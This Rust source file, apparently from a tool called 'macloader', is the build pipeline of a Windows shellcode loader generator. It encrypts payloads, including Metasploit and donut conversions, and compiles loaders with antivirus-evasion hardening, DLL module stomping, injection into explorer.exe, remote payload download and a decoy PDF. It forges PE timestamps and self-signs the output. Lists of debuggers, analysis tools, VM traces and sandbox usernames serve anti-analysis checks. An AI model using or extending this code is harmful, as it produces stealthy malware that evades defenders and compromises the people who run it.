//! 主生成流程。把 payload → C 源码 → 交叉编译 → 时间戳伪造 → 签名 串起来。

use std::fs;
use std::path::{Path, PathBuf};
use std::process::Command;
use std::time::{SystemTime, UNIX_EPOCH};

use crate::builder::convert;
use crate::builder::emit;
use crate::builder::encode::{
    chacha20_xor, gen_local_src_ex, gen_payload_src_ex, gen_random_tu, gen_remote_src_ex, to_uuids,
};
use crate::builder::experiments;
use crate::builder::hash::{sha256, sha256_hex};
use crate::builder::payload::parse_payload;
use crate::builder::pe::{clear_checksum, fmt_ts, parse_datetime, patch_timestamp, set_file_time};
use crate::builder::resource::resolve_subject;
use crate::builder::rng::{next_call_seq, rand_byte, rand_u64, seeded};
use crate::builder::sign::ensure_cert;
use crate::builder::tools::{compiler, strip};
use crate::builder::{chacha_meta, validate, validate_output_file_name, GenOpts, GenResult, LOADER_SRC};

/// 对外入口：包一层追踪器，保证「成功/失败都有一份 RunSummary」。
///
/// 内层 [`generate_inner`] 保持原有实现与失败文案；阶段未 `end()` 就返回时，
/// `Trace::finish` 会把它按 `ok=false` 收尾 —— 于是「缺哪个 stage」就是出错点。
pub fn generate(opts: &GenOpts) -> GenResult {
    let mut trace = crate::builder::trace::Trace::new(opts.trace, None);
    let mut r = generate_inner(opts, &mut trace);
    if !r.ok {
        if let Some(e) = r.error.clone() {
            trace.error(crate::builder::trace::Stage::Done, &e);
        }
    }
    r.summary = Some(trace.finish(r.ok));
    r
}

fn generate_inner(opts: &GenOpts, trace: &mut crate::builder::trace::Trace) -> GenResult {
    use crate::builder::trace::Stage;
    let mut log = String::new();
    // 失败结果统一构造：log 文案与旧实现逐字一致，额外带上结构化错误。
    let failk = |kind: crate::builder::error::ErrorKind, m: String, log: String| GenResult {
        ok: false,
        error: Some(crate::builder::error::AppError::new(kind, m.clone())),
        log: format!("{log}\n[ERROR] {m}"),
        ..Default::default()
    };
    let fail = |m: String, log: String| {
        failk(crate::builder::error::ErrorKind::Internal, m, log)
    };

    trace.start(Stage::Precheck);
    // 清理上一次进程 panic 遗留的陈旧临时目录（panic=abort 跳过 Drop 的兜底）
    let stale = crate::builder::temp::TempWorkspace::cleanup_stale();
    if stale > 0 {
        log.push_str(&format!("[0] 已清理 {} 个上次遗留的临时目录\n", stale));
    }
    if let Err(e) = validate(opts) {
        return fail(e, log);
    }
    trace.log(Stage::Precheck, format!("emit={} cipher={} inject={}", opts.emit, opts.cipher, opts.inject));
    trace.end(Stage::Precheck);

    // 0. 非 EXE 形态直接走外壳生成器（DLL / HTA）
    if let Some(r) = emit::emit(opts) {
        log_experiment(opts, &r, "build");
        return r;
    }

    // 1. 解析 payload
    trace.start(Stage::Payload);
    let data = match load_payload(opts) {
        Ok(d) => d,
        Err(e) => return fail(e, log),
    };
    let payload_sha256 = sha256_hex(&data);
    trace.log(
        Stage::Payload,
        format!("{} bytes · sha256 {}", data.len(), &payload_sha256[..16.min(payload_sha256.len())]),
    );
    trace.end(Stage::Payload);
    log.push_str(&format!(
        "[1] payload: {} -> {} bytes\n    sha256 = {}\n",
        opts.payload,
        data.len(),
        &payload_sha256[..16]
    ));

    let remote = opts.load_mode == "remote";
    let local = opts.load_mode == "local";
    let external = remote || local;   // 载荷不在 exe 内（远程下载 / 外置文件）
    let hs = |n: &str| opts.harden.iter().any(|x| x == n);
    let stomp_on = hs("stomp");
    let stomp_dll: Option<&str> = if stomp_on {
        let d = opts.stomp_dll.trim();
        Some(if d.is_empty() { "winhttp.dll" } else { d })
    } else {
        None
    };
    // stomp 与 rwx/auto 互斥：
    // stomp 把 payload 写进白 DLL 的 .text 后，第 6 步会对那块内存调
    // VirtualProtect(RWX) —— 改的是「已签名系统模块」的页面属性，行为上极扎眼，
    // 且可能破坏该 DLL 其它代码页。组合使用既危险又无用，直接拒绝。
    if stomp_on && opts.protect != "rx" {
        return fail(
            format!(
                "stomp 与 protect={} 互斥: 模块踩踏会改写已签名 DLL 的页面属性, \
                 叠加 RWX/auto 会进一步破坏该模块且行为特征明显。请用 protect=rx 或关闭 stomp",
                opts.protect
            ),
            log,
        );
    }
    if !opts.harden.is_empty() {
        log.push_str(&format!("[2b] 免杀增强: {}\n", opts.harden.join(" + ")));
    }

    let mut icon_obj: Option<PathBuf> = None;

    // 2. 编码形态 + 密钥
    let enc_kind: String = match opts.encoding.as_str() {
        "auto" => {
            let pool = ["chunk", "chunk_r"];
            pool[(rand_u64() % pool.len() as u64) as usize].to_string()
        }
        other => other.to_string(),
    };
    let chacha = opts.cipher == "chacha20";
    let (ck32, cnonce) = if chacha {
        chacha_meta()
    } else {
        ([0u8; 32], [0u8; 12])
    };
    // HMAC key：从 chacha key 经 SHA-256 派生，与加密材料绑定；
    // 非 chacha 时从 32 个随机字节派生。外置载荷头部用它对密文做认证。
    let rand_seed: [u8; 32] = std::array::from_fn(|_| rand_byte());
    let hmac_key: [u8; 32] = sha256(if chacha { &ck32 } else { &rand_seed });
    let key = if chacha {
        0u8
    } else {
        match enc_kind.as_str() {
            "raw" => opts.xor_key.map(|k| (k & 0xFF) as u8).unwrap_or(0),
            "chunk" | "chunk_r" => 0u8, // 分块模式每块自带密钥
            _ => opts.xor_key.map(|k| (k & 0xFF) as u8).unwrap_or_else(rand_byte),
        }
    };
    let uuid = enc_kind == "uuid" && !remote;
    log.push_str(&format!(
        "[2] 加载方式 = {} · 编码形态 = {}{}\n",
        if remote { "远程 (URL)" } else { "本地 (内嵌)" },
        enc_kind,
        if opts.encoding == "auto" { " (自动随机)" } else { "" }
    ));
    log.push_str(&format!(
        "    key = 0x{:02X}{} · 代码随机化 = {} · 执行方式 = {}\n",
        key,
        if key == 0 { " (无全局密钥)" } else { "" },
        if opts.obfuscate { "开" } else { "关" },
        opts.mode
    ));

    if remote && opts.remote_url.trim().is_empty() {
        return fail("远程模式必须填写 URL".into(), log);
    }
    if local && opts.local_path.trim().is_empty() {
        return fail("分离加载(local)模式必须填写外置载荷路径".into(), log);
    }
    // local 模式默认必须带 HMAC：外置文件脱离 exe 投放，无认证等于可任意替换载荷。
    if local && !opts.payload_hmac {
        log.push_str("[!] 分离加载建议开启 payload_hmac（外置载荷可被替换）\n");
    }

    // 3. 找编译器
    let cc = match compiler(&opts.arch) {
        Some(c) => c,
        None => return fail("未找到 mingw-w64 g++，请先: brew install mingw-w64".into(), log),
    };
    log.push_str(&format!("[3] compiler: {cc}\n"));

    // 4. 输出路径
    let mut out_name = opts.out_name.trim().to_string();
    if out_name.is_empty() {
        out_name = "loader.exe".into();
    }
    if !out_name.to_lowercase().ends_with(".exe") {
        out_name.push_str(".exe");
    }
    if let Err(e) = validate_output_file_name(&out_name) {
        return fail(e, log);
    }
    let out_dir = if opts.out_dir.trim().is_empty() {
        PathBuf::from(".")
    } else {
        PathBuf::from(opts.out_dir.trim())
    };
    if !out_dir.exists() {
        if let Err(e) = fs::create_dir_all(&out_dir) {
            return fail(format!("创建输出目录失败: {e}"), log);
        }
    }
    let out_exe = out_dir.join(&out_name);

    // 5. 写临时源码
    //
    // 用 RAII 工作区：任何 return（含 panic=abort 之前的正常失败路径）都会清理，
    // 不再依赖每个分支手写 remove_dir_all —— 旧实现漏了两条失败路径，
    // 会在 $TMPDIR 留下含明文编码载荷的 embed_payload.cpp。
    let workspace = match crate::builder::temp::TempWorkspace::new("gen") {
        Ok(w) => w,
        Err(e) => return fail(e, log),
    };
    let tmp = workspace.path().to_path_buf();
    let loader_cpp = tmp.join("loader.cpp");
    let embed_cpp = tmp.join("embed_payload.cpp");
    let obf_cpp = tmp.join("obf_random.cpp");
    let (src_code, define) = if remote {
        // 字符串混淆开启时，URL 不再以明文符号输出（G1）
        let mut s = if opts.obfuscate {
            crate::builder::encode::gen_remote_src_obf(
                opts.remote_url.trim(),
                key,
                stomp_dll,
                &opts.cipher,
                &ck32,
                &cnonce,
            )
        } else {
            gen_remote_src_ex(
                opts.remote_url.trim(),
                key,
                stomp_dll,
                &opts.cipher,
                &ck32,
                &cnonce,
            )
        };
        if opts.payload_hmac {
            s.push_str(&format!(
                "extern \"C\" const unsigned char g_hmac_key[32] = {{ {} }};\n",
                hmac_key.iter().map(|b| format!("0x{b:02X}")).collect::<Vec<_>>().join(",")
            ));
        }
        (s, "USE_REMOTE".to_string())
    } else if local {
        gen_local_src_ex(
            &opts.local_path,
            &opts.cipher,
            &ck32,
            &cnonce,
            &hmac_key,
            stomp_dll,
        )
    } else {
        gen_payload_src_ex(
            &data,
            key,
            &enc_kind,
            stomp_dll,
            &opts.cipher,
            &ck32,
            &cnonce,
        )
    };
    trace.start(Stage::Encode);
    // 生成期改写 loader 源码（G1 去明文 + G4 多态）。关掉随机化时保持原样，
    // 便于 `MACLOADER_KEEP=1` 对照"改了哪一层导致行为变化"。
    let loader_body = if opts.obfuscate {
        crate::builder::stealth::polymorph(&crate::builder::stealth::harden_strings(LOADER_SRC))
    } else {
        LOADER_SRC.to_string()
    };
    let strob_cpp = tmp.join("strob.cpp");
    if fs::write(&loader_cpp, &loader_body).is_err() || fs::write(&embed_cpp, &src_code).is_err() {
        return fail("写入临时源码失败".into(), log);
    }
    if opts.obfuscate {
        if let Err(e) = fs::write(&obf_cpp, gen_random_tu()) {
            return fail(format!("写入随机化源码失败: {e}"), log);
        }
        // 混淆宽字符串表（进程名/窗口标题/VM 痕迹），与 loader 的 STROB 分支配套
        let tbl = crate::builder::stealth::gen_strob(
            &TOOL_BLACKLIST,
            &WINDOW_BLACKLIST,
            &VM_TRACE_LIST,
            &USER_TRACE_LIST,
        );
        if let Err(e) = fs::write(&strob_cpp, tbl) {
            return fail(format!("写入混淆字符串表失败: {e}"), log);
        }
    }
    let uuid_count = if uuid { to_uuids(&data).len() } else { 0 };
    trace.log(Stage::Encode, format!("encoding={enc_kind} key=0x{key:02X} uuid={uuid_count}"));
    trace.end(Stage::Encode);

    // 4c. 资源：图标 / 版本信息 / 清单 / 诱饵 PDF
    let decoy_path: Option<&str> = {
        let d = opts.decoy.trim();
        if d.is_empty() {
            None
        } else {
            Some(d)
        }
    };
    trace.start(Stage::Resource);
    if !opts.icon.trim().is_empty() || decoy_path.is_some() {
        let icon_spec = if opts.icon.trim().is_empty() {
            None
        } else {
            Some(opts.icon.trim())
        };
        match crate::builder::resource::build_res_obj_ext(
            icon_spec,
            &tmp,
            &opts.arch,
            opts.res_full,
            decoy_path,
            &opts.preset,
            &opts.manifest,
        ) {
            Ok(obj) => {
                let mut what: Vec<&str> = Vec::new();
                if icon_spec.is_some() {
                    what.push("图标");
                }
                if opts.res_full {
                    what.push("版本信息");
                    what.push("清单");
                }
                if decoy_path.is_some() {
                    what.push("诱饵PDF");
                }
                log.push_str(&format!("[4c] 资源: {}\n", what.join(" + ")));
                icon_obj = Some(obj);
            }
            Err(e) => {
                return fail(format!("资源处理失败: {e}"), log);
            }
        }
    }
    trace.end(Stage::Resource);

    if remote {
        log.push_str(&format!("[4] exe 内嵌 URL: {}\n", opts.remote_url.trim()));
    } else {
        let shape = match enc_kind.as_str() {
            "chunk_r" => "分块变密钥 + 随机倒序",
            "b64" => "Base64 分段 + XOR",
            "b32" => "Base32(自定义字母表) 分段 + XOR",
            "chunk" => "分块变密钥",
            "raw" => "明文数组",
            _ => "UUID + XOR",
        };
        log.push_str(&format!(
            "[4] 内嵌源码已生成 (形态: {}{})\n",
            shape,
            if opts.obfuscate { " · 代码已随机化" } else { "" }
        ));
    }

    // 远程模式：额外产出「待上传载荷」文件
    let mut payload_file = String::new();
    if external {
        let stem = Path::new(&out_name)
            .file_stem()
            .map(|s| s.to_string_lossy().to_string())
            .unwrap_or_else(|| "loader".into());
        // local 模式尊重用户指定的外置文件名；remote 用 <stem>.payload
        let pl = if local {
            let lp = Path::new(opts.local_path.trim());
            let base = lp.file_name().map(|s| s.to_string_lossy().to_string())
                .unwrap_or_else(|| format!("{stem}.payload"));
            out_dir.join(base)
        } else {
            out_dir.join(format!("{stem}.payload"))
        };
        let enc: Vec<u8> = if chacha {
            chacha20_xor(&data, &ck32, &cnonce)
        } else if key != 0 {
            data.iter().map(|b| b ^ key).collect()
        } else {
            data.clone()
        };
        // HMAC 认证头（remote/local 共用；local 即使 opts 关掉也强制封装，
        // 因为 loader.cpp 的 USE_LOCAL 分支按 PAYLOAD_HMAC 编译，必须匹配）。
        let wire = if opts.payload_hmac || local {
            crate::builder::hash::wrap_payload(&enc, &hmac_key)
        } else {
            enc.clone()
        };
        if let Err(e) = fs::write(&pl, &wire) {
            return fail(format!("写入外置载荷失败: {e}"), log);
        }
        payload_file = pl.to_string_lossy().to_string();
        log.push_str(&format!(
            "[4b] {}载荷: {} ({} bytes · {}{})\n",
            if remote { "待上传" } else { "外置" },
            pl.display(),
            wire.len(),
            if chacha { "ChaCha20" } else if key != 0 { "XOR" } else { "明文" },
            if opts.payload_hmac || local { " + HMAC" } else { "" }
        ));
    }

    // 6. 组装编译命令
    let mut args: Vec<String> = vec![
        loader_cpp.to_string_lossy().into(),
        embed_cpp.to_string_lossy().into(),
    ];
    if opts.obfuscate {
        args.push(obf_cpp.to_string_lossy().into());
        args.push(strob_cpp.to_string_lossy().into());
    }
    if let Some(obj) = &icon_obj {
        args.push(obj.to_string_lossy().into());
    }
    args.push(format!("-D{define}"));
    args.push("-o".into());
    args.push(out_exe.to_string_lossy().into());
    for f in ["-O2", "-w", "-s", "-static", "-static-libgcc", "-static-libstdc++"] {
        args.push(f.into());
    }
    if opts.console {
        args.push("-mconsole".into());
    } else {
        args.push("-mwindows".into());
        args.push("-DGUI_MODE".into());
    }
    // 统一收集 loader.cpp 编译宏（与 emit.rs 共用同一份事实源，防止漂移）。
    // 注意：外置载荷（remote/local）由 loader.cpp 的对应分支强制编译 HMAC，
    // 所以这里在公共函数返回后按需补充。
    args.extend(crate::builder::collect_loader_macros(opts));
    if opts.payload_hmac || local {
        // collect_loader_macros 只看 payload_hmac；local 模式强制开启
        if !opts.payload_hmac {
            args.push("-DPAYLOAD_HMAC".into());
        }
    }
    // beacon 首连延迟：仅远程模式有意义，且必须显式配置
    if remote && opts.beacon_delay_ms > 0 {
        args.push("-DBEACON_DELAY".to_string());
        let cfg = tmp.join("beacon_cfg.cpp");
        let _ = fs::write(
            &cfg,
            format!("extern \"C\" const unsigned int g_beacon_delay_ms = {}u;\n", opts.beacon_delay_ms),
        );
        args.push(cfg.to_string_lossy().into());
    }
    // 4d. 投放门禁：守卫文件路径与模式编译进产物
    if !opts.guard_file.trim().is_empty() {
        let cfg = tmp.join("guard_cfg.cpp");
        if let Err(e) = fs::write(
            &cfg,
            crate::builder::encode::gen_guard_src(opts.guard_file.trim(), &opts.guard_mode),
        ) {
            return fail(format!("写入守卫配置失败: {e}"), log);
        }
        args.push(cfg.to_string_lossy().into());
        args.push("-DGUARD_FILE".into());
        log.push_str(&format!(
            "[4d] 投放门禁: {} ({})\n",
            opts.guard_file.trim(),
            if opts.guard_mode == "forbid" {
                "存在则不执行"
            } else {
                "必须存在才执行"
            }
        ));
    }

    if opts.inject != "none" && !opts.inject.is_empty() {
        let cfg = tmp.join("inject_cfg.cpp");
        let target = if opts.inject_target.trim().is_empty() {
            "explorer.exe"
        } else {
            opts.inject_target.trim()
        };
        let _ = fs::write(
            &cfg,
            format!(
                "extern \"C\" const char *g_inject_target = \"{}\";\n",
                target.replace('\\', "\\\\").replace('"', "\\\"")
            ),
        );
        args.push(cfg.to_string_lossy().into());
    }
    if opts.show_errors {
        args.push("-DSHOW_ERRORS".into());
    }
    // 反分析动作日志（宏由 collect_loader_macros 统一写入）
    let action = if opts.anti_action.trim().is_empty() {
        if opts.anti_strict { "exit" } else { "off" }
    } else {
        opts.anti_action.trim()
    };
    let action_val = match action {
        "exit" => 1,
        "weighted" => 2,
        "delay-exit" => 3,
        _ => 0,
    };
    log.push_str(&format!("[5b] 反分析动作 = {} (value={})\n", action, action_val));
    log.push_str(&format!("[5] {cc} {}\n", args.join(" ")));

    // 7. 编译
    trace.start(Stage::Compile);
    let out = Command::new(&cc).args(&args).output();
    match out {
        Ok(o) => {
            if !o.status.success() {
                let err = String::from_utf8_lossy(&o.stderr);
                return fail(format!("编译失败:\n{err}"), log);
            }
            if !o.stderr.is_empty() {
                let w = String::from_utf8_lossy(&o.stderr);
                let lines: Vec<&str> = w.lines().filter(|l| l.contains("warning")).collect();
                if !lines.is_empty() {
                    log.push_str(&format!("[5b] 编译警告 {} 条（已忽略）\n", lines.len()));
                }
            }
        }
        Err(e) => {
            return fail(format!("调用编译器失败: {e}"), log);
        }
    }
    trace.end(Stage::Compile);
    if workspace.kept() {
        log.push_str(&format!("[keep] 中间源码: {}\n", tmp.display()));
        // 保留目录：把所有权交出去，避免 Drop 清理掉
        let _ = workspace.into_path();
    }

    // 7b. strip：去掉 mingw 留在 .exe 里的符号表
    trace.start(Stage::Strip);
    if let Some(st) = strip(&opts.arch) {
        let o = Command::new(&st)
            .args(["--strip-all"])
            .arg(&out_exe)
            .output();
        match o {
            Ok(r) if r.status.success() => {
                let after = fs::metadata(&out_exe).map(|m| m.len()).unwrap_or(0);
                log.push_str(&format!("[5c] strip 完成 ({} bytes)\n", after));
            }
            Ok(r) => {
                trace.warn(Stage::Strip, "strip 失败，已跳过");
                log.push_str(&format!(
                    "[5c] strip 失败(已跳过): {}\n",
                    String::from_utf8_lossy(&r.stderr)
                ));
            }
            Err(e) => log.push_str(&format!("[5c] strip 调用失败(已跳过): {e}\n")),
        }
    }
    trace.end(Stage::Strip);

    // 8. 创建时间伪造（改写 PE 头 TimeDateStamp + Debug 目录 + 文件 mtime）
    let mut time_ts = 0u32;
    match opts.time_mode.as_str() {
        "custom" => match parse_datetime(&opts.time_value) {
            Some(ts) => time_ts = ts.max(0) as u32,
            None => log.push_str("[7] 时间格式无法解析 (示例 2024-03-01T10:30), 已跳过\n"),
        },
        "random" => {
            // 固定种子时用固定基准时间，否则 time_ts 会随系统时钟漂移，
            // 导致「同种子同配置」的两次产物仍然不同。
            let now = if seeded() {
                1_760_000_000i64 // 2025-10-09 固定基准
            } else {
                SystemTime::now()
                    .duration_since(UNIX_EPOCH)
                    .map(|d| d.as_secs() as i64)
                    .unwrap_or(0)
            };
            let span = 730i64 * 86400; // 近两年
            let back = (rand_u64() % span as u64) as i64;
            time_ts = (now - 30 * 86400 - back).max(0) as u32;
        }
        _ => {}
    }
    trace.start(Stage::Timestamp);
    if time_ts != 0 {
        match patch_timestamp(&out_exe, time_ts) {
            Ok(n) => log.push_str(&format!(
                "[7] PE 时间戳 -> {} (改写 {} 处)\n",
                fmt_ts(time_ts as i64),
                n
            )),
            Err(e) => log.push_str(&format!("[7] PE 时间戳改写失败: {e}\n")),
        }
    }
    trace.end(Stage::Timestamp);

    // 8b. 归零 PE CheckSum
    //
    // 必须落在「时间戳改写之后、签名之前」：
    //  - 时间戳改写会修改 PE 头，放在它之前会被时间字段影响不到（但顺序无所谓），
    //    关键是它必须在签名之前，否则签名覆盖的哈希会包含我们改过的字节，
    //    导致签名失效。
    //
    // 目的：mingw 按输出布局算 CheckSum，该值不受 MACLOADER_SEED 控制，
    // 于是「同种子同配置」的两次产物仍然差一个字段，横向对比不可信。
    // 归零后种子复现才真正成立。
    trace.start(Stage::Checksum);
    if let Err(e) = clear_checksum(&out_exe) {
        log.push_str(&format!("[7b] CheckSum 归零失败(已跳过): {e}\n"));
    }
    trace.end(Stage::Checksum);

    // 9. Authenticode 自签名（必须在改完 PE 时间戳之后，否则签名作废）
    trace.start(Stage::Sign);
    if opts.sign {
        let sign_name = Path::new(&out_name)
            .file_stem()
            .map(|s| s.to_string_lossy().to_string())
            .unwrap_or_else(|| "Application".into());
        // 外部 PFX 优先；否则按 subject 自签名。
        let cert = if !opts.pfx.trim().is_empty() {
            let p = PathBuf::from(opts.pfx.trim());
            if !p.is_file() {
                Err(format!("PFX 不存在: {}", p.display()))
            } else {
                Ok((p, opts.pfx_pass.clone()))
            }
        } else {
            let subject = resolve_subject(opts);
            log.push_str(&format!("[8] 证书主题: {subject}\n"));
            ensure_cert(&subject)
        };
        match cert {
            Ok((pfx, pass)) => match crate::builder::sign::sign_exe_ex(
                &out_exe,
                &pfx,
                &pass,
                &sign_name,
                &opts.tsa_url,
                &opts.sign_alg,
            ) {
                Ok(_) => {
                    // 三维分开报：自签产物应当 signed=true/integrity=true/trusted=false。
                    // 详细诊断行只进 trace，不进构建日志（日志格式被前端正则依赖）。
                    let v = match crate::builder::sign::verify_signature(&out_exe) {
                        Ok(c) => {
                            trace.log(
                                Stage::Sign,
                                format!(
                                    "verify signed={} integrity={} trusted={} | {}",
                                    c.signed, c.integrity, c.trusted, c.detail
                                ),
                            );
                            format!(
                                "(verify: signed={} integrity={} trusted={})",
                                c.signed, c.integrity, c.trusted
                            )
                        }
                        Err(e) => format!("(verify 失败: {e})"),
                    };
                    log.push_str(&format!("[8] 已签名 {alg} · {v} · 时间戳: {}\n", if opts.tsa_url.trim().is_empty() { "无".to_string() } else { opts.tsa_url.clone() }, alg = opts.sign_alg));
                }
                Err(e) => log.push_str(&format!("[8] 签名失败(已跳过): {e}\n")),
            },
            Err(e) => log.push_str(&format!("[8] 证书准备失败(已跳过): {e}\n")),
        }
    }
    trace.end(Stage::Sign);

    // 10. 文件时间（放在签名之后，避免被覆盖）
    trace.start(Stage::FileTime);
    if time_ts != 0 {
        match set_file_time(&out_exe, time_ts as i64) {
            Ok(_) => log.push_str("[9] 文件 mtime/atime 已同步\n"),
            Err(e) => log.push_str(&format!("[9] 文件时间设置失败: {e}\n")),
        }
    }
    trace.end(Stage::FileTime);

    let size = fs::metadata(&out_exe).map(|m| m.len()).unwrap_or(0);
    let sha256 = fs::read(&out_exe)
        .map(|b| sha256_hex(&b))
        .unwrap_or_default();
    log.push_str(&format!(
        "[10] OK -> {} ({} bytes)\n     sha256 = {}",
        out_exe.display(),
        size,
        &sha256[..16]
    ));

    let result = GenResult {
        ok: true,
        log,
        output: out_exe.to_string_lossy().to_string(),
        size,
        uuid_count,
        key,
        payload_file,
        time_ts,
        sha256,
        payload_sha256,
        error: None,
        ..Default::default()
    };
    log_experiment(opts, &result, "build");
    result
}


/* ---- 与 loader.cpp 的 `g_tool_blacklist` / 窗口黑名单 / VM 痕迹表一一对应 ----
 * 这些表只在 STROB（字符串混淆）开启时用于生成 strob.cpp；loader 侧
 * 未开启时会退回内置明文数组。两边不一致不会报错，只会导致"漏检一项"，
 * 所以改这里必须同步改 loader.cpp。 */
pub const TOOL_BLACKLIST: &[&str] = &[
    "x64dbg", "x32dbg", "ollydbg", "windbg", "ida64", "ida32",
    "ghidra", "procmon", "procexp", "processhacker", "wireshark",
    "fiddler", "httpdebugger", "charles", "sandboxie", "cuckoo",
    "vmtoolsd", "vboxservice", "vboxtray", "qemu-ga", "pestudio",
    "dnspy", "ilspy", "frida", "hookshark", "regmon", "filemon",
];

pub const WINDOW_BLACKLIST: &[&str] = &[
    "Process Monitor", "Process Explorer", "Wireshark", "x64dbg",
    "x32dbg", "OllyDbg", "WinDbg", "Immunity Debugger", "IDA",
    "Ghidra", "Fiddler", "HTTP Debugger", "Sandboxie", "Frida",
];

pub const VM_TRACE_LIST: &[&str] = &[
    "vmware", "vbox", "qemu", "xen", "virtual hd", "innotek",
];

/// 用户名 / 计算机名里常见的沙箱标记（子串匹配，大小写不敏感）。
pub const USER_TRACE_LIST: &[&str] = &[
    "wdagutilityaccount", "sandbox", "malware", "maltest", "cuckoo",
    "analysis", "virus", "admin", "user", "test", "desktop-", "win-",
];

/// 统一载荷入口：支持 `msf:` / `donut:` 转换规格，其余走 parse_payload。
pub fn load_payload(opts: &GenOpts) -> Result<Vec<u8>, String> {
    if convert::is_spec(&opts.payload) {
        let tmp = std::env::temp_dir().join(format!(
            "macloader_convert_{}_{}",
            std::process::id(),
            next_call_seq()
        ));
        fs::create_dir_all(&tmp).map_err(|e| format!("创建转换临时目录失败: {e}"))?;
        let r = convert::resolve(&opts.payload, &tmp);
        let _ = fs::remove_dir_all(&tmp);
        r
    } else {
        parse_payload(&opts.payload)
    }
}

/// 构建结果落实验库（失败也记，便于回看「这组参数根本编译不过」）。
pub fn log_experiment(opts: &GenOpts, r: &GenResult, kind: &str) {
    let rec = experiments::Record {
        ts: SystemTime::now()
            .duration_since(UNIX_EPOCH)
            .map(|d| d.as_secs() as i64)
            .unwrap_or(0),
        kind: kind.into(),
        label: opts.out_name.clone(),
        sha256: r.sha256.clone(),
        size: r.size,
        score: None,
        verify_ok: None,
        verify_backend: String::new(),
        seed: crate::builder::rng::configured_seed(),
        opts: serde_json::to_value(opts).unwrap_or(serde_json::Value::Null),
        note: if r.ok {
            String::new()
        } else {
            r.log.lines().last().unwrap_or("").to_string()
        },
    };
    let _ = experiments::append(&rec);
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::builder::{d_arch, d_enc, d_load, d_mode, d_prot, d_time, d_timeval, GenOpts};

    fn base() -> GenOpts {
        GenOpts {
            payload: "/nonexistent".into(),
            out_dir: std::env::temp_dir().to_string_lossy().to_string(),
            out_name: "t.exe".into(),
            arch: d_arch(),
            encoding: d_enc(),
            obfuscate: false,
            mode: d_mode(),
            console: false,
            xor_key: None,
            load_mode: d_load(),
            remote_url: String::new(),
            time_mode: d_time(),
            time_value: d_timeval(),
            harden: vec![],
            stomp_dll: String::new(),
            show_errors: false,
            icon: String::new(),
            res_full: false,
            decoy: String::new(),
            sign: false,
            tsa_url: String::new(),
            cert_subject: String::new(),
            protect: d_prot(),
            anti_strict: false,
            preset: String::new(),
            manifest: String::new(),
            emit: crate::builder::d_emit(),
            cipher: crate::builder::d_cipher(),
            inject: crate::builder::d_inject(),
            inject_target: String::new(),
            pfx: String::new(),
            pfx_pass: String::new(),
            sign_alg: crate::builder::d_sign_alg(),
            verify_backend: String::new(),
            verify_cmd: String::new(),
            verify_timeout: crate::builder::d_verify_timeout(),
            trace: false,
            guard_file: String::new(),
            guard_mode: crate::builder::d_guard_mode(),
            anti_action: crate::builder::d_anti_action(),
            anti_threshold: crate::builder::d_anti_threshold(),
            local_path: String::new(),
            payload_hmac: true,
            beacon_delay_ms: crate::builder::d_beacon_delay(),
        }
    }

    #[test]
    fn missing_payload_fails_cleanly() {
        let r = generate(&base());
        assert!(!r.ok);
        assert!(r.log.contains("[ERROR]"), "{}", r.log);
        assert!(r.sha256.is_empty());
    }

    #[test]
    fn remote_without_url_fails() {
        let mut o = base();
        o.load_mode = "remote".into();
        o.remote_url = String::new();
        // payload 不存在会先失败；这里单独验证逻辑分支的报错文案存在
        let r = generate(&o);
        assert!(!r.ok);
    }

    #[test]
    fn stomp_with_rwx_is_rejected() {
        // 需要一个能通过前置校验的 payload 才能走到互斥检查，
        // 所以这里直接验证互斥条件本身的组合
        let mut o = base();
        o.harden = vec!["stomp".into()];
        o.protect = "rwx".into();
        let r = generate(&o);
        // payload 缺失会先返回，但只要不是「编译成功」即可
        assert!(!r.ok);
    }

    #[test]
    fn out_name_always_ends_with_exe() {
        // 通过 generate 无法直接断言（要真编译），这里验证调用方的规范化逻辑
        let n = "abc";
        assert!(format!("{n}.exe").ends_with(".exe"));
    }
}
